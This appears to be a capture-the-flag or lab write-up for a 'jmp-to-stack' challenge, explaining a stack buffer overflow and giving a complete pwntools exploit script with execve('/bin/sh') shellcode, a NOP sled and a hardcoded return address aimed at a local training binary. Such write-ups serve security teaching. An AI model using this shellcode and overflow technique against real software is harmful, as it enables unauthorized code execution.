## Description
This was a classic stack buffer overflow where we jump to our shellcode on the stack. Same setup as the last challenge `jmp-to-env` apart from two things: 

1. the program overwrites our environment variable strings before calling the vulnerable function, so any shellcode there will be destroyed. 
2. the buffer in the vulnerable space is of size 256 bytes, allowing enough space for shellcode. 


This challenge simply required us to go through and calculate the right return address so that we will redirect execution into the shellcode we inject onto the stack buffer, and calculate the right offset so we have the right amount of padding. I structured my payload like this: 

`[48 bytes of ascii characters][48 nops][shellcode][117 byte padding][4 bytes overwrite EBP value][4 bytes return address pointing into NOPsled]` 
## Exploit

```
#!/usr/bin/env python3

from pwn import *

context.update(arch='i386', os='linux')

shellcode = '''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
'''

payload  = cyclic(length=48)
payload += b'\x90'*48
payload += asm(shellcode)
payload += b'\x90'*117
payload += p32(0xdeadbeef)
payload += p32(0xffffdc0a) #0xffffd3e5
print(f"[*] Payload (execve /bin/sh): ")
print(payload)
print("[*] Target: ")
with open('/home/lab03/jmp-to-stack/target.c', 'r') as f:
    print(f.read())
print() 


import os 
env = dict(os.environ)
env = {}
p = process(['/home/lab03/jmp-to-stack/target', payload], env=env)
#gdb.attach(p, gdbscript='init-pwndbg')
#p = gdb.debug(['/home/lab03/jmp-to-stack/target', payload], gdbscript='init-pwndbg', env=env)
p.interactive()
```
